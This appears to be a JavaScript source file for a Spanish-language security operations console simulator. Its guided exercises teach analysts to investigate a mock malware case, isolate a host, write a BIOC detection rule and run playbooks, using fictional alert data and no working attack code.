      { who: 'DBot', cmd: '!Set key=TestCaseKey value=Factura_Oct.docm', text: 'Key TestCaseKey set', kind: 'cmd', t: '09:20:15', tags: [] },
      { who: 'admin.soc', text: 'Revisando WS-FIN-07: parece una macro de Office que lanzó PowerShell.', kind: 'chat', t: '09:25:02', tags: [] },
      { who: 'DBot', cmd: '!file file=a3f1c07e9b2d...9c2e', text: ['File: upd.dll', 'SHA256: a3f1c07e9b2d4f6a8e1b3c5d7f9a0b2c4d6e8f0a1b3c5d7e9f1a3b5c7d9e9c2e', 'WildFire verdict: Malware', 'VirusTotal: 41/75', 'Signer: Unsigned', 'First seen: Oct 14th 2026 09:14:22', ...Array.from({ length: 40 }, (_, n) => `Engine ${String(n + 1).padStart(2, '0')}: ${n % 3 ? 'Trojan.CobaltStrike' : 'undetected'}`)].join('\n'), kind: 'cmd', t: '09:31:40', tags: [] }], term: [], killed: {}, host: 'WS-FIN-07', step: {}, running: false,
  });
  let S = null;            // se crea en init()
  let api = null;          // { store(), save(), toast() } de app.js
  let mission = null;      // { m, i }; con img y l cuando es la guía de una imagen de Estudio

  // ---------------------------------------------------------------- explicaciones de cada pantalla
  const INFO = {
    dashboard: ['Dashboard', 'El tablero: un resumen de lo que pasa ahora. Haz clic en un número para ver de dónde sale.', ['m4-l3', 'm4-l4']],
    cases: ['Cases', 'Cada caso junta los issues de un mismo ataque. A la izquierda, la lista; a la derecha, el detalle con sus pestañas.', ['m10-l2', 'm10-l11', 'm10-l12']],
    issues: ['Issues', 'Cada fila es un aviso. El punto verde indica que está unido (stitched) a los registros del equipo. Clic derecho o ⋮ abre las acciones.', ['m10-l1', 'm10-l6']],
    causality: ['Causality View', 'Quién abrió a quién. Haz clic en cada proceso para ver qué hizo. El marcado como CGO es donde empezó todo.', ['m10-l7']],
    timeline: ['Timeline View', 'Lo mismo que la causalidad, pero ordenado por hora. Rojo: issues de Cortex. Naranja: BIOC y correlation. Azul: eventos e informativos.', ['m10-l7']],
    starred: ['Starred Issues', 'Reglas que ponen una estrella a los issues importantes para verlos primero. Destacan; no cambian la gravedad.', ['m10-l1', 'm7-l2']],
    exclusions: ['Issue Exclusions', 'Una exclusión esconde el aviso, pero el agente sigue protegiendo. Para que deje de bloquear se usa una excepción.', ['m10-l5']],
    actions: ['Action Center', 'El historial de las acciones lanzadas a los equipos y cómo terminó cada una. A la izquierda, lo que sigue aplicado ahora (Currently Applied Actions).', ['m10-l3', 'm9-l1']],
    adetail: ['Action Center', 'El detalle de una acción: sobre qué equipos corrió, cómo terminó y, si trajo archivos, Download files.', ['m10-l3']],
    rules: ['Detection Rules', 'IOC: un dato malo conocido. BIOC: una conducta. Correlation: varios eventos juntos, con XQL.', ['m10-l9', 'm10-l10']],
    endpoints: ['All Endpoints', 'Los equipos con agente. Clic derecho sobre una fila (o ⋮) abre tres grupos: Endpoint Control, Security Operations y Endpoint Data. Al pasar el mouse por una fila aparecen atajos al final.', ['m9-l1', 'm10-l3', 'm12-l1']],
    terminal: ['Live Terminal', 'Una sesión en vivo con el equipo, incluso si está aislado. Puedes ver procesos, terminarlos y escribir comandos.', ['m10-l3']],
    policy: ['Prevention Policy Rules', 'Las reglas se leen de arriba abajo y gana la primera que coincide. Cambia el orden y mira qué política recibe el equipo.', ['m9-l5']],
    playbook: ['Work Plan', 'El playbook ejecutándose paso a paso en un issue. Las tareas pueden ser automáticas, condicionales o pedirte una respuesta.', ['m11-l1', 'm11-l2', 'm11-l5']],
    xql: ['XQL Search', 'Escribe una consulta y pulsa Run. Clic derecho (o ⋮) en una fila de resultados para investigar su cadena de causalidad.', ['m10-l8']],
    queries: ['Query Center', 'El historial de consultas ejecutadas. Clic derecho (o ⋮) en una para abrirla, renombrarla o programarla. Las dos flechas ⇄ indican que la lanzó una programación.', ['m10-l8']],
    scheduled: ['Scheduled Queries', 'Las consultas que se ejecutan solas. Una recién programada aparece aquí, y en el Query Center solo después de su primera ejecución.', ['m10-l8']],
    jobs: ['Jobs', 'Un Job ejecuta un playbook sin esperar un issue: por hora o cuando un feed trae cambios.', ['m11-l4']],
  };
  const NAV = [
    ['Dashboards & Reports', ['dashboard']], ['Cases & Issues', ['cases', 'issues', 'starred', 'exclusions']], ['Investigation & Response', ['#Search', 'builder', 'queries', 'scheduled', '#Automation', 'playbook', 'jobs', '#Response', 'actions']],
    ['Threat Management', ['rules']], ['Inventory', ['#Endpoints', 'endpoints', 'policy', 'profiles']], ['Settings', ['datasets']],
  ];
  // Pantallas que no están en el menú → entrada del menú que se marca
  const PARENT = { adetail: 'actions', xql: 'builder', qform: 'builder', corr: 'rules', biocf: 'rules', prof: 'profiles' };

  // ---------------------------------------------------------------- misiones
  // at: selectores que se resaltan; gana el último visible (así el resaltado sigue al menú abierto)
  const cx = a => `[data-cx="${a}"]`;
  const MISSIONS = [
    { id: 'caso', t: 'Lee un caso de principio a fin', l: 'm10-l11', steps: [
      ['Abre Cases en el menú de la izquierda.', 'screen:cases', [cx('go|cases')]],
      ['Elige el caso 214, el de mayor puntuación.', 'case:214', [cx('case|214')]],
      ['Arriba, la barra Case by MITRE ATT&CK resume tácticas y técnicas. Despliégala con ⌄: cada táctica es una columna y debajo van sus técnicas, con color según la gravedad.', 'mx', [cx('mx')]],
      ['Abre Key Assets & Artifacts para ver equipos, usuarios y archivos implicados.', 'tab:Key Assets & Artifacts', [cx('tab|Key Assets & Artifacts')]],
      ['Abre Timeline y fíjate en por qué entró cada issue al caso.', 'tab:Timeline', [cx('tab|Timeline')]],
      ['Asígnate el caso.', 'assign', [cx('assign')]]],
      fin: 'Este es el recorrido normal: puntuación, implicados, historia y responsable. Los issues quedaron juntos porque comparten cadena, host, usuario o hash.' },
    { id: 'cgo', t: 'Encuentra el origen del ataque (CGO)', l: 'm10-l7', steps: [
      ['Abre Issues.', 'screen:issues', [cx('go|issues')]],
      ['En "Memory dumping with comsvcs.dll" abre el menú ⋮ y elige Investigate Causality Chain → Open Card.', 'card:1005', [cx('menu|issue|1005'), cx('sub|causal'), cx('card|1005')]],
      ['El aviso saltó en un rundll32.exe. Ahora haz clic en el proceso marcado CGO.', 'node:word', [cx('node|word')]],
      ['Compara: haz clic en OUTLOOK.EXE. Abrió Word, pero no es el culpable.', 'node:outlook', [cx('node|outlook')]],
      ['Marca "Mostrar región del ataque": el recuadro encierra el CGO y todo lo que cuelga de él. OUTLOOK queda fuera.', 'region', ['[data-cx-change="region"]']],
      ['Haz clic en rundll32.exe, el que carga upd.dll (marcado con ▲ issues).', 'node:dll', [cx('node|dll')]],
      ['Abajo está la tabla de eventos de ese proceso, con pestañas por tipo y su cantidad. Abre Network: ahí está la conexión al C2.', 'etab:Network', [cx('etab|Network')]],
      ['A la izquierda, Information Overview muestra el issue y los PROCESS DETAILS del proceso elegido: Path, Pid, Sha256, Signature, Cmd… Revisa la firma y el veredicto de WildFire.', null, ['.cx-cside']]],
      fin: 'El aviso apareció en el robo de contraseñas, pero la raíz fue el documento de Word. Si solo frenas rundll32, la puerta de entrada sigue abierta.' },
    { id: 'linea', t: 'Ordena el ataque en el tiempo', l: 'm10-l7', steps: [
      ['Abre Issues.', 'screen:issues', [cx('go|issues')]],
      ['En "WildFire Malware" usa ⋮ → Investigate Causality Chain → Open Timeline.', 'timeline:1003', [cx('menu|issue|1003'), cx('sub|causal'), cx('time|1003')]],
      ['Haz clic en un punto de la línea para ver qué proceso fue.', 'dot', ['.cx-dot']]],
      fin: 'Causality View responde "quién abrió a quién". Timeline View responde "en qué orden". Es la misma historia vista de dos formas.' },
    { id: 'rehacer', t: 'Recupera una consulta y vuelve a ejecutarla', l: 'm10-l8', steps: [
      ['Abre Query Center.', 'screen:queries', [cx('go|queries')]],
      ['En XQL-QUERY-1728244 usa clic derecho (o ⋮) → Show results → Open in same tab.', 'open:XQL-QUERY-1728244', [cx('menu|queries|1'), cx('sub|show'), '#cxMenu ' + cx('qopen|1')]],
      ['Busca el evento 4724: intentos de cambiar la clave de otra cuenta. Pulsa Run para ejecutarla otra vez.', 'run', [cx('xrun')]],
      ['Vuelve a Query Center y compara las dos filas con el mismo nombre.', 'screen:queries', [cx('go|queries')]]],
      fin: 'La nueva ejecución conserva el nombre, pero estrena Query ID y Execution ID. Así puedes distinguir una de otra.' },
    { id: 'programar', t: 'Programa una consulta', l: 'm10-l8', steps: [
      ['Abre Query Center.', 'screen:queries', [cx('go|queries')]],
      ['En XQL-QUERY-1786185 usa clic derecho (o ⋮) → Schedule.', 'ask:schedule', [cx('menu|queries|0'), cx('qsched|0')]],
      ['Déjala diaria y pulsa OK.', 'scheduled', [cx('do-sched')]],
      ['Abre Scheduled Queries: ahí está, aunque aún no se haya ejecutado.', 'screen:scheduled', [cx('go|scheduled')]],
      ['Simula que llegó la hora con el botón de la primera fila.', 'sched-run', [cx('srun|0')]],
      ['Vuelve a Query Center. Ahora sí aparece, con las flechas ⇄.', 'screen:queries', [cx('go|queries')]],
      ['En esa fila usa clic derecho (o ⋮) → Show Scheduled Query.', 'show-sched', [cx('menu|queries|0'), cx('qshowsched|0')]]],
      fin: 'Pregunta típica de examen: si una consulta no aparece en el Query Center, lo más probable es que esté programada y aún no haya corrido. Cada ejecución conserva el Query ID y estrena Execution ID.' },
    { id: 'caza', t: 'De un resultado a la cadena de causalidad', l: 'm10-l8', steps: [
      ['Abre Query Center.', 'screen:queries', [cx('go|queries')]],
      ['En XQL-QUERY-1786185 usa clic derecho (o ⋮) → Show results → Open in same tab.', 'open:XQL-QUERY-1786185', [cx('menu|queries|0'), cx('sub|show'), '#cxMenu ' + cx('qopen|0')]],
      ['Busca la fila donde WINWORD.EXE abre powershell.exe. Clic derecho (o ⋮) → Investigate Causality Chain → Open Card in same tab.', 'row:ps', ['tr[data-node="ps"] .cx-dots', cx('sub|rcausal'), cx('rcard')]],
      ['Haz clic en el proceso marcado CGO.', 'node:word', [cx('node|word')]]],
      fin: 'Empezaste con una fila suelta y terminaste viendo toda la historia. Eso es investigar una pista (lead).' },
    { id: 'aislar', t: 'Aísla el equipo comprometido', l: 'm10-l3', steps: [
      ['Abre All Endpoints.', 'screen:endpoints', [cx('go|endpoints')]],
      ['En WS-FIN-07 usa ⋮ → Security Operations → Isolate Endpoint.', 'ask:isolate', [cx('menu|ep|WS-FIN-07'), cx('sub|secops'), cx('isolate|WS-FIN-07')]],
      ['Confirma el aislamiento.', 'isolated:WS-FIN-07', [cx('do-isolate|WS-FIN-07')]],
      ['Revisa el resultado en el Action Center.', 'screen:actions', [cx('go|actions')]]],
      fin: 'El equipo quedó sin red, pero sigue hablando con Cortex: por eso todavía puedes usar Live Terminal. Prueba a aislar MAC-DEV-04, que está desconectado: quedará Pending.' },
    { id: 'terminal', t: 'Termina un proceso con Live Terminal', l: 'm10-l3', steps: [
      ['Abre All Endpoints.', 'screen:endpoints', [cx('go|endpoints')]],
      ['En WS-FIN-07 usa ⋮ → Security Operations → Initiate Live Terminal.', 'screen:terminal', [cx('menu|ep|WS-FIN-07'), cx('sub|secops'), cx('terminal|WS-FIN-07')]],
      ['Termina el rundll32.exe que carga upd.dll.', 'kill:dll', [cx('kill|dll')]],
      ['Escribe whoami en la consola y pulsa Enter.', 'cmd:whoami', ['#cxTermIn']]],
      fin: 'Cortaste el proceso que hablaba con el atacante. Falta limpiar la persistencia: la clave Run del registro y el archivo upd.dll.' },
    { id: 'excluir', t: 'Quita un falso positivo', l: 'm10-l5', steps: [
      ['Abre Issues.', 'screen:issues', [cx('go|issues')]],
      ['"Rare process execution in organization" solo listaba impresoras. Usa ⋮ → Manage Issue → Exclude Issue.', 'ask:exclude', [cx('menu|issue|1014'), cx('sub|manage'), cx('exclude|1014')]],
      ['Crea la exclusión.', 'excluded', [cx('do-exclude|1014')]],
      ['Mira la regla creada en Issue Exclusions.', 'screen:exclusions', [cx('go|exclusions')]]],
      fin: 'El aviso desaparece, pero la protección sigue igual. Si un programa legítimo estuviera bloqueado, necesitarías una excepción, no una exclusión.' },
    { id: 'estrella', t: 'Destaca lo que más importa', l: 'm10-l1', steps: [
      ['Abre Starred Issues.', 'screen:starred', [cx('go|starred')]],
      ['Pulsa Add Starring Configuration.', 'ask:star', [cx('add-star')]],
      ['Crea la regla con el host SRV-FILE-02.', 'starred', [cx('do-star')]],
      ['Vuelve a Issues y busca las estrellas nuevas.', 'screen:issues', [cx('go|issues')]]],
      fin: 'Los issues del servidor de archivos tienen estrella sin tocar su gravedad. Destacar sirve para ordenar tu trabajo.' },
    { id: 'bioc', t: 'Crea una regla BIOC y pásala a prevención', l: 'm10-l9', steps: [
      ['Abre Detection Rules.', 'screen:rules', [cx('go|rules')]],
      ['Pulsa Add BIOC.', 'ask:bioc', [cx('rtab|BIOC'), cx('add-bioc')]],
      ['Arriba está XQL Search, para escribir la regla con código. Abajo, los formularios por tipo. Elige Process.', 'bioc-form', [cx('bioc-form|process')]],
      ['Primero una regla a medias. En NAME escribe powershell.exe: el proceso que se abre.', 'set:f.vals.NAME=powershell.exe', ['[data-cx-f="f.vals.NAME"]']],
      ['Aprieta Test: la regla se prueba con los datos pasados.', 'btest', [cx('btest')]],
      ['Mira la tabla: además del ataque salen TI y RR. HH., que usan PowerShell para trabajar. Son falsos positivos. Para afinar, aprieta + PROCESS.', 'add:proc', [cx('fadd|proc')]],
      ['En PROCESS_NAME escribe WINWORD.EXE: quién abre PowerShell.', 'set:f.vals.PROCESS_NAME=WINWORD.EXE', ['[data-cx-f="f.vals.PROCESS_NAME"]']],
      ['Aprieta Test otra vez.', 'btest-clean', [cx('btest')]],
      ['Ahora solo sale el ataque. Aprieta Save: no termina la regla, pasa al paso 2.', 'bioc-2', [cx('bsave')]],
      ['Type pasa a ser la Category del issue. Elige Execution.', 'set:f.type=Execution', ['[data-cx-f="f.type"]']],
      ['Elige la gravedad High: con Medium o High se crea un caso.', 'set:f.sev=High', ['[data-cx-f="f.sev"]']],
      ['Aprieta Create.', 'bioc-new', [cx('bcreate')]],
      ['Lee qué generó tu regla. Después cierra con Entendido.', 'closed', [cx('cancel')]],
      ['Para que también bloquee, paso 1: un perfil de Restricciones con Custom Prevention Rules activado. Abre Prevention Profiles.', 'screen:profiles', [cx('go|profiles')]],
      ['Aprieta Add Profile.', 'ask:profile', [cx('padd')]],
      ['Marca el tipo Restrictions.', 'ptype:Restrictions', ['input[value="Restrictions"]']],
      ['Aprieta Next.', 'prof:Restrictions', [cx('pnext')]],
      ['En Custom Prevention Rules quita la marca de Use Default.', 'pdef:4_Action Mode', [cx('pdef|4_Action Mode')]],
      ['Elige Enabled. Fíjate en el seguro: si una regla salta más de 100 veces en 30 minutos, se apaga sola.', 'set:p.vals.4_Action Mode=Enabled', ['[data-cx-f="p.vals.4_Action Mode"]']],
      ['El nombre es obligatorio. Escribe: Prevención BIOC', 'set:p.name=Prevención BIOC', ['[data-cx-f="p.name"]']],
      ['Aprieta Create.', 'prof-saved', [cx('psave')]],
      ['Paso 2: vuelve a Detection Rules.', 'screen:rules', [cx('go|rules')]],
      ['En tu regla abre ⋮ y elige Add to restrictions profile.', 'ask:bprof', [cx('rtab|BIOC'), cx('menu|bioc|1'), cx('bprof|1')]],
      ['Solo se puede marcar el perfil que tiene Custom Prevention Rules activado. Márcalo.', 'bpick', ['input[name="cxBP"]:not(:disabled)']],
      ['Aprieta Add.', 'bioc-prevent', [cx('bprof-do|1')]],
      ['Compruébalo en el perfil. Abre Prevention Profiles.', 'screen:profiles', [cx('go|profiles')]],
      ['Abre tu perfil Prevención BIOC.', 'popen', [cx('popen|2')]],
      ['En Custom Prevention Rules, la tabla Prevention BIOC Rules muestra tu regla: está vinculada y previene. # of Issues en 0: todavía no ha bloqueado nada.', null, ['#cxPs4']]],
      fin: 'Primero se prueba con datos pasados, para no llenar la consola de falsos positivos. La gravedad decide si nace un caso. Una BIOC solo avisa; al agregarla a un perfil de Restricciones con Custom Prevention Rules, el agente también bloquea.' },
    { id: 'playbook', t: 'Ejecuta un playbook y responde su pregunta', l: 'm11-l2', steps: [
      ['Abre Issues.', 'screen:issues', [cx('go|issues')]],
      ['En "WildFire Malware" usa ⋮ → Run Automation → Select Automation.', 'ask:auto', [cx('menu|issue|1003'), cx('sub|auto'), cx('qauto|1003')]],
      ['Arriba están las Quick Actions: una acción suelta (aislar, escanear, avisar por Slack…). Abajo, los playbooks. Elige Malware Investigation and Response.', 'screen:playbook', [cx('play|1003')]],
      ['El playbook se detuvo a preguntarte. Responde Yes o No.', 'answer', [cx('answer|Yes')]]],
      fin: 'La tarea condicional eligió el camino sola; la de recopilación de datos esperó a una persona. Eso es el Work Plan: el playbook en marcha.' },
    { id: 'job', t: 'Programa un Job', l: 'm11-l4', steps: [
      ['Abre Jobs.', 'screen:jobs', [cx('go|jobs')]],
      ['Pulsa New Job.', 'ask:job', [cx('add-job')]],
      ['Debe reaccionar cuando un feed traiga indicadores nuevos. Elige el trigger correcto.', 'trigger:feed', ['input[value="feed"]']],
      ['Crea el Job.', 'job:feed', [cx('do-job')]]],
      fin: '"Cuando el feed cambie" = Triggered by delta in feed. "Cada día a las 6" habría sido Time triggered.' },
    { id: 'politica', t: 'Arregla una política mal ordenada', l: 'm9-l5', steps: [
      ['Abre Prevention Policy Rules.', 'screen:policy', [cx('go|policy')]],
      ['SRV-FILE-02 recibe la regla equivocada. Sube "Servidores críticos" al primer lugar.', 'policy-ok', [cx('up|1')]]],
      fin: 'Gana la primera regla que coincide. Por eso las específicas van arriba y las generales abajo.' },
    { id: 'war', t: 'Trabaja en la War Room', l: 'm10-l12', steps: [
      ['Abre Cases.', 'screen:cases', [cx('go|cases')]],
      ['Elige el caso 214.', 'case:214', [cx('case|214')]],
      ['Abre la pestaña Case War Room.', 'tab:Case War Room', [cx('tab|Case War Room')]],
      ['Mira las entradas: cada una tiene autor, fecha y hora. Las respuestas de DBot dicen qué comando se ejecutó (Command: …). Arriba, los filtros Chats, Notes, Case History, Commands…', null, ['.cx-war']],
      ['Escribe ! en la línea de comandos de abajo. Se abre la lista de Scripts; a la derecha, la descripción y los ARGUMENTS (con * rojo los obligatorios).', 'bang', ['#cxWarIn']],
      ['Consulta la IP del atacante: pulsa el ejemplo !ip (o escribe !ip ip=185.220.101.47).', 'fill:ip', [cx('fill|!ip ip=185.220.101.47')]],
      ['Envía el comando con Enter o con ➤.', 'war:ip', [cx('war-send')]],
      ['En la respuesta de DBot abre Actions y elige Mark as note: queda destacada como nota del caso.', 'wnote', ['.cx-went:last-child [data-cx^="menu|went|"]', '[data-cx^="wnote|"]']]],
      fin: 'El signo ! ejecuta comandos, / acciones del sistema y @ llama a un compañero. Todo queda escrito en el caso; lo importante se marca como nota.' },
  ];

  // ---------------------------------------------------------------- piezas
  const sev = s => `<span class="cx-sev ${s}">${cap(s)}</span>`;
  const btn = (action, label, cls = '', extra = '') => `<button type="button" class="cx-btn ${cls}" data-cx="${esc(action)}" ${extra}>${label}</button>`;
  const link = (action, label) => `<button type="button" class="cx-link" data-cx="${esc(action)}">${label}</button>`;
  const table = (heads, rows, empty = 'No hay resultados.') => `<div class="cx-scroll"><table class="cx-table"><thead><tr>${heads.map(h => `<th scope="col">${h}</th>`).join('')}</tr></thead><tbody>${rows.length ? rows.join('') : `<tr><td colspan="${heads.length}">${empty}</td></tr>`}</tbody></table></div>`;
  const head = (title, note = '', right = '') => `<div class="cx-head"><h2>${title}</h2><span class="cx-muted">${note}</span><span class="cx-right">${right}</span></div>`;
  // Pantallas con formularios: viven en console-screens.js y usan estas mismas piezas
  const FORMS = window.CONSOLE_SCREENS({ get S() { return S; }, data: DATA, times: Object.keys(TIMES), esc, btn, link, head, table, runXql,
    dialog: (...x) => dialog(...x), closeDialog: () => closeDialog(), emit: e => emit(e), go: s => go(s), render: () => render(), val: id => val(id), toast: t => api.toast(t), run: () => QACT.xrun(),
    openQuery: ({ text, time, tab }) => { S.q = { ...blank(), text, time, tab }; S.flt.res = []; S.sel = null; S.screen = 'xql'; render(); } });
  const theCase = () => S.cases.find(c => c.id === S.caseId);
  const caseIssues = id => S.issues.filter(i => i.incident_id === id && !i.excluded);
  const issue = id => S.issues.find(i => i.alert_id === Number(id));
  const ep = name => S.endpoints.find(e => e.endpoint_name === name);
  const policyFor = e => S.policies.find(p => p.test(e));
  const caseById = id => S.cases.find(c => c.id === Number(id));
  const ago = h => !h ? 'just now' : h < 24 ? `${h} hour${h > 1 ? 's' : ''} ago` : `${Math.round(h / 24)} day${Math.round(h / 24) > 1 ? 's' : ''} ago`;
  const caseStatus = c => `<span class="cx-cst ${c.status === 'Resolved' ? 'done' : c.status === 'In Progress' ? 'prog' : ''}">${c.status === 'Resolved' ? `Resolved - ${esc(c.reason || 'Other')}` : c.status}</span>`;
  const verdict = v => /Malware|Malicious/.test(v) ? 'bad' : /Grayware|Suspicious/.test(v) ? 'warn' : /Benign/.test(v) ? 'ok' : '';
  const sdots = list => `<span class="cx-sdots">${SEV.slice(0, 4).map(s => { const n = list.filter(i => i.severity === s).length; return n ? `<span data-tip="${cap(s)}"><i class="${s}"></i>${n}</span>` : ''; }).join('')}</span>`;
  // Filtros de la lista de casos: Status != Resolved, Tags = ... y My Cases
  function caseRows() {
    const order = { upd: (a, b) => (a.upd || 0) - (b.upd || 0), score: (a, b) => b.score - a.score, sev: (a, b) => SEV.indexOf(a.sev) - SEV.indexOf(b.sev) }[S.csort];
    return S.cases.filter(c => (!S.cflt || c.status !== 'Resolved') && (!S.ctag || (c.tags || []).some(t => t.join(' | ') === S.ctag)) && (!S.cmine || c.assignee === 'Tú')).sort(order);
  }
  const caseFilters = () => `<div class="cx-fbar"><span class="cx-fchip">Last Updated = Last 30 days</span>${S.cflt ? `<span class="cx-fchip">Status != Resolved ${btn('cflt', '×', 'cx-ico', 'aria-label="Quitar el filtro de estado"')}</span>` : ''}${S.ctag ? `<span class="cx-fchip">Tags = ${esc(S.ctag)} ${btn('ctagx', '×', 'cx-ico', 'aria-label="Quitar el filtro de tag"')}</span>` : ''}${btn('cclear', '🗑', 'cx-ico', 'aria-label="Borrar filtros" data-tip="Borrar todos los filtros"')}${btn('creset', '↺', 'cx-ico', 'aria-label="Volver a los filtros iniciales" data-tip="Volver a los filtros iniciales"')}</div>`;

  const catOf = i => CATEGORY[i.alert_id] || TACTIC[i.alert_id] || 'Other';
  const fv = (i, k) => k === 'cgo' ? cgoName(i) : k === 'category' ? catOf(i) : String(i[k] === null || i[k] === undefined ? '' : i[k]);
  const ILABEL = { alert_name: 'Name', category: 'Category', severity: 'Severity', alert_source: 'Detection Method', host_name: 'Host', user_name: 'User', cgo: 'CGO Name', status: 'Status' };
  function issueTable(list) {
    const ip = list.find(i => i.alert_id === S.ipanel), td = (k, v) => `<td data-k="${k}">${v}</td>`;
    const t = table(['', '', 'Name', 'Issue Domain', 'Category', 'Severity', 'Detection Method', 'Host', 'User', 'CGO Name', 'Tags', 'Observation Time', 'Status', ''], list.map(i => `<tr data-row="issue|${i.alert_id}" class="${i.alert_id === S.ipanel ? 'on' : ''}">
      <td><input type="checkbox" class="cxIs" value="${i.alert_id}" ${S.isel.includes(i.alert_id) ? 'checked' : ''} aria-label="Elegir ${esc(i.alert_name)}"></td>
      <td><span class="cx-dotst ${chainOf(i) || i.cloud ? 'on' : ''}" data-tip="${chainOf(i) ? 'Verde: unido (stitched) a los registros del equipo; puedes abrir su tarjeta de causalidad' : i.cloud ? 'Verde: unido a los registros de la nube (CloudTrail)' : 'Gris: sin registros del equipo, no hay cadena que abrir'}"></span></td>
      ${td('alert_name', `${i.starred ? '<span data-tip="Destacado: cumple una regla Starred.">★</span> ' : ''}${link(`issue|${i.alert_id}`, esc(i.alert_name))}`)}<td>Security</td>${td('category', catOf(i))}${td('severity', sev(i.severity))}${td('alert_source', esc(i.alert_source))}${td('host_name', esc(i.host_name || '—'))}${td('user_name', esc(i.user_name || '—'))}${td('cgo', esc(cgoName(i) || '—'))}
      <td><span class="cx-tag"><b>DS</b> ${esc(DATA_SRC[i.alert_source] || i.alert_source)}</span></td><td>${fmtDate(i._time)}</td>${td('status', i.status)}
      <td>${btn(`menu|issue|${i.alert_id}`, '⋮', 'cx-dots', `aria-label="Acciones de ${esc(i.alert_name)}" aria-haspopup="menu"`)}</td></tr>`));
    return ip ? `<div class="cx-isplit">${t}${issuePanel(ip)}</div>` : t;
  }
  // Panel lateral del issue: la tabla queda a la izquierda
  function issuePanel(i) {
    const tab = S.iptab || 'Overview', c = caseById(i.incident_id), ch = chainOf(i), e = i.host_name && ep(i.host_name);
    const path = []; if (ch) { let n = ch.nodes.find(x => x.issues.includes(i.alert_id)); while (n) { path.unshift(n); n = ch.nodes.find(x => x.id === n.parent); } }
    const tabs = {
      Overview: () => `<div class="cx-ipcols"><div><h4>Description</h4><p>${esc(i.alert_name)}${i.host_name ? ` on ${esc(i.host_name)}` : ''}, detected by ${esc(i.alert_source)}.${ch ? ` The causality chain starts at ${esc(cgoName(i))} (CGO).` : ''}</p></div>
          <dl class="cx-dl"><dt>Assignee</dt><dd>${esc(i.assignee)}</dd><dt>Status</dt><dd>${i.status}</dd><dt>Action</dt><dd>${esc(i.action)}</dd><dt>Created</dt><dd>${fmtDate(i._time)}</dd><dt>Updated</dt><dd>${fmtDate(i._time + 3600000)}</dd></dl></div>
        <h4>MITRE ATT&amp;CK</h4><p>${esc(TACTIC[i.alert_id] || '—')} › ${esc(i.mitre_technique || '—')}</p>
        <h4>Affected Assets</h4><p>${i.host_name ? `🖥 ${esc(i.host_name)} <span class="cx-muted">${e ? e.ip_address : ''}</span><br>` : ''}${i.user_name ? `👤 ${esc(i.user_name)}` : ''}${!i.host_name && !i.user_name ? 'Ninguno' : ''}</p>
        <h4>Linked Cases</h4><p>${c ? link(`case|${c.id}`, `ID-${c.id} | ${esc(c.title || c.name)}`) : '—'}</p>
        <h4>Evidence</h4>${path.length ? `<div class="cx-evid">${path.map(n => `<span class="${n.issues.includes(i.alert_id) ? 'on' : ''}">${esc(n.name)}${n.id === ch.cgo ? ' <b>CGO</b>' : ''}</span>`).join('<i aria-hidden="true">→</i>')}</div>${btn(`card|${i.alert_id}`, 'Open Card')}` : i.cloud ? `<div class="cx-evid"><span>${i.cloud.ip}</span><i>→</i><span class="on">${esc(i.user_name)}</span><i>→</i><span>IAM</span></div>${btn(`card|${i.alert_id}`, 'Open Card')}` : `<p class="cx-muted">Sin cadena de procesos: el issue viene solo de ${esc(i.alert_source)}.</p>`}`,
      'War Room': () => `<div class="cx-war">${S.war.slice(-4).map(w => `<div class="cx-went"><span class="cx-av ${w.who === 'DBot' ? 'bot' : ''}" aria-hidden="true">${esc(w.who[0])}</span><div><div class="cx-whead"><b>${esc(w.who)}</b> <time>${w.t}</time></div><pre>${esc(w.text.slice(0, 160))}</pre></div></div>`).join('')}</div><p class="cx-muted">Es la War Room del caso ${c ? link(`case|${c.id}`, `ID-${c.id}`) : ''}.</p>`,
      'Work Plan': () => S.running && S.issue === i.alert_id ? flowHTML() : `<p>No hay un playbook corriendo en este issue.</p>${btn(`qauto|${i.alert_id}`, 'Run Automation', 'primary')}`,
    };
    return `<aside id="cxIPanel" class="cx-ipanel"><div class="cx-iph">${sev(i.severity)}${btn(`istar|${i.alert_id}`, i.starred ? '★' : '☆', 'cx-dots', 'aria-label="Destacar issue"')}<b>#${i.alert_id}</b><span class="cx-tag">Security</span><span class="cx-muted">Open for 1 day</span><span class="cx-tag">${esc(i.alert_source)}</span><span class="cx-right">${btn('ipclose', '✕', 'cx-dots', 'aria-label="Cerrar el detalle"')}</span></div>
      <h3>${esc(i.alert_name)}</h3><div class="cx-tabs">${Object.keys(tabs).map(t => `<button type="button" data-cx="iptab|${t}" class="${t === tab ? 'on' : ''}" aria-pressed="${t === tab}">${t}</button>`).join('')}</div>${tabs[tab]()}</aside>`;
  }
  // Work Plan: el playbook dibujado con sus ramas; verde = hecho, naranja = esperando, gris = no tomado
  function flowHTML() {
    const st = S.step, P = Object.fromEntries(PLAYBOOK.map(p => [p.id, p]));
    const cls = k => !st[k] ? '' : /^Esperando/.test(st[k]) ? 'wait' : st[k] === 'Omitida' ? 'skip' : 'ok';
    const lbl = k => !st[k] ? (S.running ? 'Pending' : 'Not executed') : /^Esperando/.test(st[k]) ? 'Waiting for input' : st[k] === 'Omitida' ? 'Skipped' : `Completed${/: (Yes|No)$/.test(st[k]) ? ` · ${st[k].split(': ')[1]}` : ''}`;
    const node = k => { const p = P[k]; return `<div class="cx-pbn ${cls(k)} ${p.type === 'CONDITION' ? 'cond' : ''}"><small>#${p.n} ${p.type}</small><b>${p.name}</b><span>${lbl(k)}${cls(k) === 'ok' && p.out ? ` · ${esc(p.out)}` : ''}</span>${cls(k) === 'wait' ? `<div class="cx-row">${btn('answer|Yes', 'Yes, isolate', 'primary')}${btn('answer|No', 'No')}</div>` : ''}</div>`; };
    return `<div class="cx-pb"><span class="cx-tag">Malware Investigation and Response</span><div class="cx-pbn start ok"><b>Playbook Starts</b></div>${node('hash')}${node('cond')}
      <div class="cx-pbsplit"><div><span class="cx-pbl yes">YES</span>${node('ask')}<div class="cx-pbsplit"><div><span class="cx-pbl yes">YES</span>${node('iso')}</div><div><span class="cx-pbl">NO</span><p class="cx-muted">No se aísla</p></div></div>${node('note')}</div>
      <div><span class="cx-pbl else">ELSE</span>${node('close')}</div></div></div>`;
  }
  function cloudCard(i) {
    const c = i.cloud, tab = S.ctab || 'Issues', ops = ['AssumeRole', 'GetCallerIdentity', 'ListRoles', 'GetRolePolicy', 'ListAttachedRolePolicies', 'CreateAccessKey'];
    const evs = Array.from({ length: c.events }, (_, k) => ({ t: fmtDate(i._time - (c.events - 1 - k) * 41000), op: ops[k % ops.length], res: k % 9 === 4 ? 'AccessDenied' : 'SUCCESS' }));
